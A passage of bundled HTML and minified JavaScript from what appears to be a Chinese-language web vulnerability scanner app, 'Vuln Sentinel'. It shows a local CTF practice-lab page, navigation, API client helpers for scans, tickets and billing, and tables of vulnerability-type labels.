          <div class="sf-section"><h4>服务指纹</h4><div class="sf-list" id="sf-fp"></div></div>
        </div>
      </div>
    </div>
  </div>
</div>

<!-- CTF 靶场（真靶场：自己构造请求打进去） -->
<div class="page" id="page-lab">
  <div class="workbench-header">
    <h1 class="workbench-title">CTF 靶场</h1>
    <span class="workbench-subtitle">真漏洞靶站：自己改参数试 payload，拿到 flag 才算过</span>
  </div>
  <div class="lab-intro">
    每关是一个跑在本地的虚拟靶站。请求由你用真实语法构造，服务端也用真实解析器处理
    （真 SQL、真路径归一化、真模板求值、真 XML 实体展开），但文件系统、shell、网络都是靶场自己的
    虚拟层——不会读写你的磁盘，也不会发起任何对外连接。
  </div>
  <div class="lab-overview">
    <span class="lab-overview-label">已通关 <b id="lab-done">0</b></span>
    <div class="lab-prog"><div class="lab-prog-fill" id="lab-prog-fill"></div></div>
    <span class="lab-overview-stat">已覆盖 <b id="lab-cats">0</b> 类漏洞</span>
  </div>
  <div class="lab-layout">
    <div class="lab-side">
      <div class="lab-side-head">
        <span>关卡</span>
        <button class="lab-refresh" id="lab-refresh" title="重新载入">↻</button>
      </div>
      <div id="lab-list" class="lab-list"></div>
    </div>
    <div class="lab-main">
      <div class="lab-head">
        <h2 class="lab-current-title" id="lab-current-title">选择关卡</h2>
        <span class="lab-current-cat" id="lab-current-cat"></span>
      </div>
      <p class="lab-brief" id="lab-brief">从左侧选一关开始。</p>
      <div class="lab-objective" id="lab-objective"></div>

      <div class="lab-live" id="lab-live">
        <div class="lab-live-row">
          <span class="lab-live-label">真实地址</span>
          <code class="lab-live-url" id="lab-live-url">选关后显示</code>
          <button class="lab-btn tiny" id="lab-live-copy" title="复制到剪贴板">复制</button>
          <button class="lab-btn tiny" id="lab-live-open" title="在浏览器里打开">打开</button>
        </div>
        <div class="lab-live-row">
          <span class="lab-live-label">站点入口</span>
          <div class="lab-live-links" id="lab-live-links"></div>
        </div>
        <details class="lab-burp" id="lab-burp">
          <summary>用 Burp / curl 打这一关</summary>
          <div class="lab-burp-body">
            <p class="lab-burp-tip">
              这一关是真实 HTTP 服务，下面这段可以直接粘进 Burp 的 Repeater。
              地址里的 <code>&lt;token&gt;</code> 已换成你当前的登录态。
            </p>
            <pre id="lab-burp-text" class="lab-burp-text"></pre>
            <div class="lab-tool-btns">
              <button class="lab-btn" id="lab-burp-copy">复制请求</button>
              <button class="lab-btn" id="lab-burp-copy-hdr">只复制认证头</button>
            </div>
          </div>
        </details>
      </div>

      <div class="lab-section-title">构造请求</div>
      <div class="lab-req-bar">
        <select id="lab-method" class="lab-method">
          <option>GET</option><option>POST</option><option>PUT</option>
          <option>PATCH</option><option>DELETE</option>
        </select>
        <input id="lab-path" class="lab-path" spellcheck="false" placeholder="/path?key=value">
        <button class="lab-btn primary" id="lab-send">发送</button>
        <button class="lab-btn" id="lab-reset" title="清掉这一关的运行时状态">重置靶站</button>
      </div>
      <div class="lab-req-grid">
        <div class="lab-req-col">
          <label class="lab-field-label" for="lab-headers">请求头（每行一个 <code>Key: Value</code>）</label>
          <textarea id="lab-headers" class="lab-textarea" spellcheck="false" rows="4"></textarea>
        </div>
        <div class="lab-req-col">
          <label class="lab-field-label" for="lab-body">请求体</label>
          <textarea id="lab-body" class="lab-textarea" spellcheck="false" rows="4"></textarea>
        </div>
      </div>

      <div class="lab-section-title">响应</div>
      <div class="lab-resp">
        <div class="lab-resp-head"><span id="lab-resp-status">未发送</span></div>
        <pre id="lab-resp-body" class="lab-resp-body placeholder">点「发送」看靶站怎么回你。</pre>
      </div>

      <details class="lab-tool" id="lab-tool">
        <summary>编码工具（Base64 / URL）——构造 payload 用</summary>
        <div class="lab-tool-body">
          <textarea id="lab-tool-input" class="lab-textarea" spellcheck="false" rows="3"
            placeholder="把要编码或解码的内容贴进来"></textarea>
          <div class="lab-tool-btns">
            <button class="lab-btn" id="lab-b64-enc">Base64 编码</button>
            <button class="lab-btn" id="lab-b64-dec">Base64 解码</button>
            <button class="lab-btn" id="lab-url-enc">URL 编码</button>
            <button class="lab-btn" id="lab-url-dec">URL 解码</button>
          </div>
          <pre id="lab-tool-output" class="lab-tool-output placeholder">结果会显示在这里。</pre>
        </div>
      </details>

      <div class="lab-section-title">提交 flag</div>
      <div class="lab-flag-bar">
        <input id="lab-flag-input" class="lab-flag-input" spellcheck="false" placeholder="FLAG{...}">
        <button class="lab-btn primary" id="lab-flag-submit">提交</button>
      </div>
      <div class="lab-status" id="lab-status">改好参数就点「发送」。</div>

      <div class="lab-hint-bar">
        <button class="lab-btn" id="lab-hint-btn">看提示</button>
      </div>
      <div id="lab-hint-list" class="lab-hint-list"></div>
      <div id="lab-result" class="lab-result"></div>
    </div>
  </div>
</div>

<nav class="bottom-nav">

  <div class="nav-brand" title="Vuln Sentinel">

    <svg viewBox="0 0 512 512" aria-hidden="true" focusable="false"><defs><linearGradient id="vsNavS" x1=".15" y1="0" x2=".6" y2="1"><stop offset="0" stop-color="#6D91D2"/><stop offset="1" stop-color="#3F63A6"/></linearGradient><linearGradient id="vsNavV" x1="0" y1="0" x2=".3" y2="1"><stop offset="0" stop-color="#8FDCA8"/><stop offset="1" stop-color="#5CBB7C"/></linearGradient></defs><path d="M256 37 L393 185 L393 357 L256 475 L119 357 L119 185 Z" fill="#121C30" stroke="url(#vsNavS)" stroke-width="46" stroke-linejoin="round"/><path d="M188 188 L256 333 L325 188" fill="none" stroke="url(#vsNavV)" stroke-width="74" stroke-linecap="round" stroke-linejoin="round"/><circle cx="226" cy="226" r="16" fill="#FFFFFF"/><circle cx="286" cy="226" r="16" fill="#FFFFFF"/></svg>

  </div>

  <button class="nav-item active" data-page="home" onclick="navigateTo('home')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M3 9l9-7 9 7v11a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z"/><polyline points="9 22 9 12 15 12 15 22"/></svg>

    <span>首页</span>

  </button>

  <button class="nav-item" data-page="scan" onclick="navigateTo('scan')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="11" cy="11" r="8"/><line x1="21" y1="21" x2="16.65" y2="16.65"/></svg>

    <span>扫描</span>

  </button>

  <button class="nav-item" data-page="fixer" onclick="navigateTo('fixer')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M14.7 6.3a1 1 0 0 0 0 1.4l1.6 1.6a1 1 0 0 0 1.4 0l3.77-3.77a6 6 0 0 1-7.94 7.94l-6.91 6.91a2.12 2.12 0 0 1-3-3l6.91-6.91a6 6 0 0 1 7.94-7.94l-3.76 3.76z"/></svg>

    <span>修复器</span>

  </button>

  <button class="nav-item" data-page="tickets" onclick="navigateTo('tickets')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M9 11l3 3L22 4"/><path d="M21 12v7a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h11"/></svg>

    <span>工单</span>

  </button>

  <button class="nav-item" data-page="wb" onclick="navigateTo('wb')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z"/></svg>

    <span>AI 工作台</span>

  </button>

  <button class="nav-item" data-page="surface" onclick="navigateTo('surface')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><polygon points="12 2 22 8.5 22 15.5 12 22 2 15.5 2 8.5 12 2"/><line x1="12" y1="2" x2="12" y2="22"/><line x1="2" y1="12" x2="22" y2="12"/></svg>

    <span>攻击面</span>

  </button>

  <button class="nav-item" data-page="billing" onclick="navigateTo('billing')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="2" y="5" width="20" height="14" rx="2"/><line x1="2" y1="10" x2="22" y2="10"/></svg>

    <span>计费</span>

  </button>

  <button class="nav-item" data-page="lab" onclick="navigateTo('lab')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 2L2 7l10 5 10-5-10-5z"/><path d="M2 17l10 5 10-5M2 12l10 5 10-5"/></svg>

    <span>靶场</span>

  </button>

  <button class="nav-item" data-page="audit" onclick="navigateTo('audit')">

    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 2l7 4v6c0 5-3.8 9.7-7 10-3.2-.3-7-5-7-10V6l7-4z"/><path d="M9 12l2 2 4-4"/></svg>

    <span>审计</span>

  </button>

  <button class="nav-item" data-page="profile" onclick="navigateTo('profile')">

    <div style="position:relative">

      <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"/><circle cx="12" cy="7" r="4"/></svg>

      <span id="nav-alert-badge" style="display:none;position:absolute;top:-4px;right:-6px;background:var(--danger);color:#fff;font-size:10px;font-weight:700;padding:1px 5px;border-radius:2px;min-width:16px;text-align:center">0</span>

    </div>

    <span>我的</span>

  </button>

</nav>



<!-- 右上角主题切换按钮 -->

<button class="theme-fab" id="theme-fab" onclick="toggleThemeQuick()" aria-label="切换明暗主题" title="切换主题">

  <svg id="theme-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="width:20px;height:20px">

    <circle cx="12" cy="12" r="5"/><path d="M12 1v2M12 21v2M4.22 4.22l1.42 1.42M18.36 18.36l1.42 1.42M1 12h2M21 12h2M4.22 19.78l1.42-1.42M18.36 5.64l1.42-1.42"/>

  </svg>

</button>

`;function ct(e){return document.getElementById(e)||null}function xi(e,t){let i=ct(e);i&&(i.textContent=t)}function On(e,t){let i=ct(e);i&&(i.innerHTML=t)}function $e(e,t){let i=ct(e);i&&(i.style.display=t)}function k(e){if(e==null)return"";let t=document.createElement("div");return t.appendChild(document.createTextNode(String(e))),t.innerHTML}function _e(e){return String(e??"").replace(/'/g,"&#39;").replace(/"/g,"&quot;")}function pt(e){try{return/^https?:\/\//i.test(e)||(e="http://"+e),new URL(e).hostname}catch{return e.replace(/^https?:\/\//i,"").split("/")[0]}}function bt(e){return e=parseInt(e,10),isNaN(e)&&(e=0),e>=75?"#73c990":e>=50?"#f0a732":"#c75450"}function qe(e,t,i){if(!e)return;const s=t==null||t===""||t==="--"||t==="-",r=Number(t);e.textContent=s?"--":String(t);const a=s||!isNaN(r)&&r===0;e.style.color=a?"var(--text-secondary)":i||"var(--text)"}function Yt(e){return e=parseInt(e,10),isNaN(e)&&(e=0),e=Math.max(0,Math.min(100,e)),e>=75?"conic-gradient(#73c990 0% "+e+"%, #334155 "+e+"% 100%)":e>=50?"conic-gradient(#f0a732 0% "+e+"%, #334155 "+e+"% 100%)":"conic-gradient(#c75450 0% "+e+"%, #334155 "+e+"% 100%)"}function Mn(e){return e==="严重"||e==="critical"||e==="高风险"||e==="high"?"high":e==="中风险"||e==="medium"?"medium":"low"}function Pt(e){return navigator.clipboard&&navigator.clipboard.writeText?navigator.clipboard.writeText(e):new Promise((t,i)=>{try{let s=document.createElement("textarea");s.value=e,s.style.position="fixed",s.style.left="-9999px",document.body.appendChild(s),s.select(),document.execCommand("copy"),document.body.removeChild(s),t()}catch(s){i(s)}})}function li(e){if(!e)return"-";try{const t=new Date(e);if(isNaN(t.getTime()))return e;const i=s=>String(s).padStart(2,"0");return`${t.getFullYear()}-${i(t.getMonth()+1)}-${i(t.getDate())} ${i(t.getHours())}:${i(t.getMinutes())}`}catch{return e}}const pn={recharge:"充值",refund:"退款",verify_fix:"修复验证",apply_fix_and_rescan:"应用修复并复测"},Jr={quick:"快速扫描",standard:"标准扫描",deep:"深度扫描"},Kr=/^(scan:|batch_scan:|verify_fix$|apply_fix_and_rescan$)/;function Yr(e){if(!e)return"额度变动";if(pn[e])return pn[e];if(e.indexOf("scan:")===0){const t=e.slice(5);return Jr[t]||"扫描（"+t+"）"}return e.indexOf("batch_scan:")===0?"批量扫描 "+e.slice(11):e}function Qr(e){const t=Number(e&&e.amount)||0;return Kr.test(e&&e.action||"")?-Math.abs(t):Math.abs(t)}function We(e){if(!e)return"未知错误";let t="";return typeof e.error=="string"&&e.error?t=e.error:typeof e.detail=="string"&&e.detail?t=e.detail:Array.isArray(e.detail)&&e.detail.length>0?t=e.detail.map(function(i){return i?typeof i=="string"?i:typeof i.msg=="string"&&i.msg?i.msg:Array.isArray(i.loc)&&i.loc.length?String(i.loc[i.loc.length-1]):"":""}).filter(Boolean).join("；"):typeof e.message=="string"&&e.message?t=e.message:t="请求失败",typeof e.code=="string"&&!t.includes(e.code)&&e.code!=="ERROR"&&(t+="（"+e.code+"）"),e.restricted_code==="restricted"?t+="（该目标类型受限，请确认您拥有合法授权后再扫描）":e.restricted_code==="ownership_required"?t+="，请先完成域名归属验证。":e.restricted_code==="unauthorized"&&(t+="（请先确认您有权扫描该目标）"),t}function di(e){return e&&e._status===402&&e.code==="PAYMENT_REQUIRED"}function ii(e){return di(e)?typeof e.message=="string"&&e.message||"额度不足，请充值后再试":""}function yt(e){let t=e&&(e.message||e.error||e.detail)||String(e)||"未知错误";return/timeout|timed out/i.test(t)?"请求超时，请检查网络连接或稍后重试":/network|fetch|internet|offline|failed to fetch|connect/i.test(t)?"网络连接异常，请确认本地后端已启动，或检查防火墙是否拦截了 127.0.0.1:8011":/403|forbidden/i.test(t)?"请求被拒绝，请检查权限或目标授权状态":/404|not found/i.test(t)?"请求的资源不存在，请确认接口或页面地址是否正确":/500|502|503|504|server error/i.test(t)?"服务器暂时不可用，请稍后重试，或重启本地后端后再试":/unauthorized|401|未登录|登录|token|jwt/i.test(t)?"登录状态已过期，请重新登录":/dns|resolve|name or service not known/i.test(t)?"目标域名无法解析，请检查网址是否正确":/connection refused|econnrefused/i.test(t)?"本地服务未启动或端口被占用，请重新打开安装包或检查 8011 端口":t}function ue(e,t){let i=ct(e);i&&(t?(i._originalText=i.textContent,i.textContent="处理中...",i.disabled=!0):(i.textContent=i._originalText||i.textContent,i.disabled=!1))}function $i(e,t,i,s){let r=ct(e);if(!r)return;if(i<=1){r.innerHTML="";return}let a="",o=5,n=Math.max(1,t-Math.floor(o/2)),l=Math.min(i,n+o-1);l-n<o-1&&(n=Math.max(1,l-o+1)),t>1&&(a+='<button class="page-btn" data-page="'+(t-1)+'">上一页</button>');for(let u=n;u<=l;u++)a+='<button class="page-btn '+(u===t?"active":"")+'" data-page="'+u+'">'+u+"</button>";t<i&&(a+='<button class="page-btn" data-page="'+(t+1)+'">下一页</button>'),r.innerHTML=a,r.querySelectorAll(".page-btn").forEach(function(u){u.addEventListener("click",function(){let g=parseInt(this.dataset.page,10);s&&s(g)})})}var es={header:"相关响应头",detected:"检测结果",reason:"判断依据",impact:"影响说明",value:"当前值",check_scope:"检测范围",limitation:"检测局限",param:"问题参数",payload:"测试 Payload",url:"问题 URL",path:"暴露路径",status:"响应状态",snippet:"内容片段",library:"组件名称",version:"当前版本",detected_version:"当前版本",min_safe_version:"安全版本",cve:"关联 CVE",missing_flags:"缺失安全标志",redirect_to:"重定向目标",os:"操作系统",body_hint:"响应特征",days_left:"证书剩余天数",method:"检测方法"},ts=["detected","header","reason","impact","value","check_scope","limitation","param","payload","url","path","status","snippet","library","version","detected_version","min_safe_version","cve","missing_flags","redirect_to","os","body_hint","days_left","method"];function Ii(e){if(!e||typeof e!="object")return"";let t=Object.keys(e).filter(function(r){return e[r]!==void 0&&e[r]!==null&&e[r]!==""});if(t.length===0)return"";let i=[];return ts.forEach(function(r){t.indexOf(r)>=0&&i.push(r)}),t.forEach(function(r){i.indexOf(r)<0&&i.push(r)}),'<div style="margin-top:10px">'+i.map(function(r){let a=es[r]||r,o=e[r],n="";if(r==="detected"){let l=o?"#c75450":"#73c990",u=o?"已检测到":"未检测到";n='<span style="color:'+l+';font-weight:600;font-size:12px">'+u+"</span>"}else if(r==="payload")n='<code style="background:#3b0d0d;color:#fecaca;padding:2px 8px;border-radius:2px;font-size:12px;word-break:break-all;border:1px solid rgba(199,84,80,0.35)">'+k(o)+"</code>";else if(r==="url"||r==="path")n='<code style="background:#2b2b2b;padding:2px 8px;border-radius:2px;font-size:12px;word-break:break-all">'+k(o)+"</code>";else if(r==="cve"){let l=String(o),u=l.match(/CVE-\d{4}-\d{4,7}/gi)||[];if(u.length>0){n=u.map(function(c){return'<span style="display:inline-block;background:#c75450;color:#fff;padding:2px 8px;border-radius:2px;font-size:11px;font-weight:700;letter-spacing:0.3px">'+k(c)+"</span>"}).join(" ");let g=l.replace(/CVE-\d{4}-\d{4,7}/gi,"").replace(/[,\s、，；;]+/g," ").trim();g&&(n+=' <span style="font-size:12px;color:var(--text-secondary)">'+k(g)+"</span>")}else n='<span style="display:inline-block;background:#c75450;color:#fff;padding:2px 8px;border-radius:2px;font-size:11px;font-weight:700">'+k(l)+"</span>"}else r==="missing_flags"?n=(Array.isArray(o)?o:[o]).map(function(u){return'<code style="background:rgba(240,167,50,0.1);color:#f0a732;padding:2px 8px;border-radius:2px;font-size:12px">'+k(u)+"</code>"}).join(" "):r==="status"||r==="days_left"?n='<span style="font-weight:600;color:var(--text-primary);font-size:12px">'+k(o)+"</span>":r==="snippet"?n='<code style="background:#1e293b;color:#e2e8f0;padding:6px 8px;border-radius:2px;font-size:11px;word-break:break-all;display:block;white-space:pre-wrap;max-height:160px;overflow:auto">'+k(o)+"</code>":n='<span style="font-size:12px;color:var(--text)">'+k(o)+"</span>";return'<div style="margin-bottom:8px"><span style="display:inline-block;min-width:80px;color:var(--text-secondary);font-size:12px;font-weight:600">'+a+"</span> "+n+"</div>"}).join("")+"</div>"}function Rn(e){return e?String(e).replace(/\/+$/,""):""}function Fn(){const e=[];typeof window<"u"&&window.__CONFIG__&&window.__CONFIG__.api_base_url&&e.push(Rn(window.__CONFIG__.api_base_url));const t=typeof window<"u"&&(window.location.protocol==="tauri:"||window.location.protocol==="asset:"||window.location.hostname==="tauri.localhost");return typeof window<"u"&&(window.location.protocol==="http:"||window.location.protocol==="https:")&&!t&&e.push(""),e.push("http://127.0.0.1:8011"),e.push("http://127.0.0.1:8000"),[...new Set(e)]}const Pn=Fn()[0]||"";async function Qe(e){const t=e.headers&&e.headers.get("content-type")||"",s=(await e.text()).trim();if(/^<!doctype\s+html\b/i.test(s)||/^<html[\s>]/i.test(s)||!t.toLowerCase().includes("json")&&s.startsWith("<"))throw new Error("本地后端没有正确响应，请确认安装包内本地服务已启动后重试");if(!s)return{};try{return JSON.parse(s)}catch{throw new Error("本地后端返回了无效数据，请重启安装包后重试")}}function is(e){return new Promise(function(t){setTimeout(t,e)})}function Ui(e,t){if(!e||e.status<500)return t;const i=t&&(t.detail||t.error||t.message),s=typeof i=="string"&&i.trim()?i.trim():"服务端错误（HTTP "+e.status+"）",r=new Error(s);throw r.status=e.status,r}let un=25e3;function xt(){try{return localStorage.getItem("vs_token")}catch{return null}}function Hn(e){try{localStorage.setItem("vs_token",e)}catch{}}function qi(){try{localStorage.removeItem("vs_token")}catch{}}function le(){return!!xt()}function ns(){try{return localStorage.getItem("vs_username")||""}catch{return""}}function rs(){try{return localStorage.getItem("vs_role")||"member"}catch{return"member"}}function jn(e){try{localStorage.setItem("vs_role",e||"member")}catch{}}function ss(){try{return localStorage.getItem("vs_system_role")||"user"}catch{return"user"}}function Nn(){const e=xt(),t={"Content-Type":"application/json"};return e&&(t.Authorization="Bearer "+e),t}let Ti=null;function as(e){Ti=typeof e=="function"?e:null}function ye(e){return e?e.authExpired===!0?!0:e.status===401&&!le():!1}function os(){if(Ti)try{Ti()}catch{}}async function fe(e,t={}){t.headers=Object.assign({},Nn(),t.headers||{});const i=!!t.skipAuthExpiry,s=Fn(),r=[];for(const g of s){const c=Rn(g),p=c?c+e:e;r.push(p),e.startsWith("/api/")&&!e.startsWith("/api/v1/")&&c&&r.push(c+"/api/v1"+e.slice(4))}let a=null;const o=r.length>1,n=String(t.method||"GET").toUpperCase(),l=Date.now();for(const g of r){let c=0;for(;;)try{const p=await fetch(g,t);if(a=p,o&&p.status===404||o&&p.status>=500&&n==="GET"||o&&p.ok&&(p.headers.get("content-type")||"").toLowerCase().includes("text/html"))break;if(p.status===401&&!i){qi();try{localStorage.removeItem("vs_username")}catch{}os();const v=new Error("登录状态已过期，请重新登录后再继续使用扫描功能");throw v.noRetry=!0,v.authExpired=!0,v.status=401,v}return p}catch(p){if(p&&p.noRetry)throw p;if(c+=1,Date.now()-l>=un)break;await is(Math.min(250*Math.pow(1.5,c-1),2500))}}if(a)return a;const u=Math.max(1,Math.round(un/1e3));throw new Error(`无法连接扫描服务（已等待 ${u} 秒），请稍后重试或重启应用`)}async function we(e,t,i={}){const s=await fe(e,Object.assign({method:"POST",body:JSON.stringify(t)},i)),r=await Qe(s);return r&&typeof r=="object"&&(r._status=s.status,r._statusText=s.statusText),r}async function me(e){const t=await fe(e),i=await Qe(t);return i&&typeof i=="object"&&(i._status=t.status,i._statusText=t.statusText),Ui(t,i)}async function ci(e){const t=await fe(e,{method:"DELETE"}),i=await Qe(t);return i&&typeof i=="object"&&(i._status=t.status,i._statusText=t.statusText),Ui(t,i)}async function Dn(e,t){const i=await fe(e,{method:"PATCH",body:JSON.stringify(t)}),s=await Qe(i);return s&&typeof s=="object"&&(s._status=i.status,s._statusText=i.statusText),Ui(i,s)}function ls(){return me("/api/config")}function ds(e){return we("/api/auth/password-reset/confirm",e,{skipAuthExpiry:!0})}function cs(){return we("/api/auth/resend-verification",{},{skipAuthExpiry:!0})}function ps(e){return we("/api/auth/verify-email",e,{skipAuthExpiry:!0})}function us(){return me("/api/me/credits")}function fs(e=20,t=0){return me("/api/usage?limit="+encodeURIComponent(e)+"&offset="+encodeURIComponent(t))}function gs(){return me("/api/me/notifications")}function vs(e){return we("/api/me/notifications",e)}function Wi(e){return we("/api/scan",e)}function _t(e=50){return me("/api/history?limit="+e)}function hs(){return ci("/api/history")}function ms(e=""){return me("/api/scan/tasks"+(e?"?status="+encodeURIComponent(e):""))}function bs(e){return we("/api/scan/tasks/"+encodeURIComponent(e)+"/pause",{})}function ys(e){return we("/api/scan/tasks/"+encodeURIComponent(e)+"/resume",{})}function xs(e){return we("/api/scan/tasks/"+encodeURIComponent(e)+"/cancel",{})}function ws(e){return we("/api/scan/tasks/"+encodeURIComponent(e)+"/retry",{})}function ks(e,t=30){let i="/api/trend?limit="+t;return me(i)}function _s(e){return we("/api/verify-fix",e)}function Ss(e){return we("/api/fix-tickets",e)}function Es(e){return me("/api/fix-tickets")}function Ht(e,t){return Dn("/api/fix-tickets/"+e,t)}function $n(e){return ci("/api/fix-tickets/"+e)}function zs(e,t="markdown"){return fe("/api/fix-tickets/"+e+"/export?format="+encodeURIComponent(t),{method:"GET"})}function Cs(){return me("/api/fix-tickets/meta/collaborators")}function Is(){return me("/api/assets")}function Ts(e){return we("/api/assets",e)}function Ls(e,t){return Dn("/api/assets/"+e,t)}function As(e){return ci("/api/assets/"+e)}function Un(e=1,t=20,i=!1){return me("/api/alerts?page="+e+"&limit="+t+"&unread_only="+i)}function qn(e){return we("/api/alerts/"+e+"/read",{})}function Bs(){return me("/api/alerts/unread-count")}function Os(e){return we("/api/ai-advisor",e,{skipAuthExpiry:!0})}function Ms(e=50,t=0,i="",s={}){let r="/api/admin/audit-logs?limit="+encodeURIComponent(e)+"&offset="+encodeURIComponent(t);return i&&(r+="&action="+encodeURIComponent(i)),["user_id","username","resource_type","resource_id","status","start_at","end_at"].forEach(function(a){s[a]&&(r+="&"+a+"="+encodeURIComponent(s[a]))}),me(r)}function Rs(){return me("/api/admin/audit-logs/summary")}function Fs(e=30){return me("/api/admin/dashboard/stats?days="+encodeURIComponent(e))}async function Ps(e={}){const t=new URLSearchParams(e).toString(),i=await fe("/api/admin/audit-logs/export"+(t?"?"+t:""),{skipAuthExpiry:!0}),s=await i.text();if(!i.ok){let r="日志导出失败";try{r=JSON.parse(s).detail||r}catch{}throw new Error(r)}return{content:s,filename:"audit-logs.csv"}}function Hs(e=50,t=0,i="",s=""){let r="/api/admin/email-logs?limit="+encodeURIComponent(e)+"&offset="+encodeURIComponent(t);return i&&(r+="&email_type="+encodeURIComponent(i)),s&&(r+="&status="+encodeURIComponent(s)),me(r)}function js(e="",t="",i=""){let s="/api/admin/users?limit=100";return e&&(s+="&query="+encodeURIComponent(e)),t&&(s+="&role="+encodeURIComponent(t)),i!==""&&(s+="&active="+encodeURIComponent(i)),me(s)}async function Wn(e,t){const i=await fe("/api/admin/users/"+encodeURIComponent(e),{method:"PATCH",headers:{"X-Admin-Confirm":"CONFIRM"},body:JSON.stringify(t)});return Qe(i)}function Ns(e){return fe("/api/report/src-export",{method:"POST",body:JSON.stringify(e)})}function Ds(e){return we("/api/finding/verify-reproduce",e)}function $s(e){return we("/api/finding/verify-poc",e)}function Zn(e){return we("/api/finding/feedback",e)}function Us(){return me("/api/billing/plans")}function qs(e){return we("/api/billing/order",e)}function Ws(e){return me("/api/billing/order/"+encodeURIComponent(e))}function Zs(e=50,t=0){return me("/api/billing/recharges?limit="+encodeURIComponent(e)+"&offset="+encodeURIComponent(t))}let Li=[],qt=0;const Vs=3,Gs=2500;function z(e,t){Li.push({msg:e,type:t}),Vn()}function ve(e,t){if(ye(e)){z("登录已过期，请重新登录后再操作","warn");return}z(t,"error")}function Vn(){if(qt>=Vs||Li.length===0)return;let e=Li.shift();qt++;let t=document.getElementById("toast-container");if(!t){qt--;return}let i=document.createElement("div");i.className="toast";let s="ℹ️";e.type==="error"?s="[错误]":e.type==="success"?s="[成功]":e.type==="warn"&&(s="[警告]");let r=document.createElement("span");r.textContent=s+" ",r.style.marginRight="6px",i.appendChild(r),i.appendChild(document.createTextNode(e.msg)),e.type==="error"?i.classList.add("error"):e.type==="success"&&i.classList.add("success"),t.appendChild(i),requestAnimationFrame(function(){requestAnimationFrame(function(){i.classList.add("show")})}),setTimeout(function(){i.classList.add("hiding"),i.classList.remove("show"),setTimeout(function(){i.parentNode&&i.parentNode.removeChild(i),qt--,Vn()},300)},Gs)}const Xs=(...e)=>typeof window.navigateTo=="function"&&window.navigateTo(...e),ni={critical:0,high:1,medium:2,low:3,info:4},Gn={critical:"严重",high:"高危",medium:"中危",low:"低危",info:"信息"},Xn={critical:"high",high:"high",medium:"medium",low:"low",info:"info"},Jn={sqli:"SQL 注入",xss:"跨站脚本",csrf:"跨站请求伪造",ssti:"模板注入",open_redirect:"开放重定向",cmdi:"命令注入",traversal:"路径遍历",deserialization:"不安全反序列化",ssrf:"服务端请求伪造",xxe:"XML 外部实体注入",idor:"不安全直接对象引用",info_leak:"信息泄露",auth_weakness:"认证薄弱",bruteforce_protection:"防爆破不足",unauthorized_access:"未授权访问",api_auth_missing:"API 鉴权缺失",sensitive_config_exposure:"敏感配置泄露",clickjacking:"点击劫持",file_upload:"不安全文件上传",logic_bypass:"业务逻辑绕过",sri_missing:"SRI 完整性缺失",supply_chain_exposure:"供应链风险"},Js=[{label:"公开暴露面",types:new Set(["discovery_exposure","well_known_exposure","exposed_endpoint","backup_exposure","sensitive_path","sensitive_config_exposure","directory_listing","server_exposure","info_leak","passive_exposure","api_surface_exposure"]),keywords:["敏感路径","敏感文件","备份","目录","信息泄露","source map","调试","公开","well-known","api 文档","swagger","openapi","metrics","actuator","console","phpinfo"]},{label:"配置与响应头",types:new Set(["header_missing","cookie_security","cors_misconfig","csp_weakness","trace_method","ssl"]),keywords:["CSP","Cookie","CORS","HSTS","X-Frame-Options","TRACE","TLS","HTTPS"]},{label:"认证与授权",types:new Set(["csrf","auth_weakness","bruteforce_protection","api_auth_missing","broken_access_control","idor","unauthorized_access","logic_bypass","clickjacking"]),keywords:["认证","授权","登录","越权","权限","爆破","CSRF","IDOR","劫持"]},{label:"注入与输入验证",types:new Set(["sqli","ssti","reflected_xss","xxe","cmdi","traversal","ssrf","open_redirect","deserialization"]),keywords:["注入","XSS","XXE","命令","遍历","SSRF","重定向","反序列化"]},{label:"组件与供应链",types:new Set(["outdated_component","supply_chain_exposure"]),keywords:["组件","框架","版本","CVE","供应链","第三方资源","明文资源"]}],fn={公开暴露面:0,配置与响应头:1,认证与授权:2,注入与输入验证:3,组件与供应链:4,其他风险:5};let Te=[],Rt=0,vt="generic",Pe=null,Zi="",ot=!1,Kn=0,Qt={total:0,fp_count:0};function Ks(e){if(!e||!Array.isArray(e.findings))return!1;if(e.findings.length===0)return typeof e.score=="number"&&typeof e.risk_level=="string"&&!!e.summary;const t=e.findings[0];return t&&typeof t=="object"&&"id"in t&&"severity"in t&&"evidence"in t}function Yn(e){const t=String((e==null?void 0:e.type)||(e==null?void 0:e.vulnerability_type)||"").toLowerCase(),i=[e==null?void 0:e.name,e==null?void 0:e.title,e==null?void 0:e.summary,e==null?void 0:e.description,t].filter(Boolean).join(" ").toLowerCase();for(const s of Js)if(s.types.has(t)||s.keywords.some(r=>i.includes(r.toLowerCase())))return s.label;return"其他风险"}function Qn(e){const t=new Map;return(e||[]).forEach(i=>{const s=Yn(i);t.has(s)||t.set(s,{label:s,items:[],counts:{critical:0,high:0,medium:0,low:0,info:0}});const r=t.get(s);r.items.push(i);const a=String((i==null?void 